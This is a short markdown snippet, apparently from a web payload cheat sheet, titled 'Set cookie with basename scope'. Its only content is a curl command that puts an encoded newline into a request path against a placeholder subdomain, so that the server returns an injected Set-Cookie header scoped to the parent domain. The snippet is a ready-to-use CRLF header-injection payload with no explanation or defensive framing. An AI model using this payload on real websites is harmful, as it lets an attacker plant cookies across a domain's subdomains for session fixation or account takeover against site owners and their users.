## Set cookie with basename scope

```bash
$ curl -s -L -I "http://subdomain.example/%0aSet-Cookie:crlf=injection;domain=example.com" -c cookie-monster
```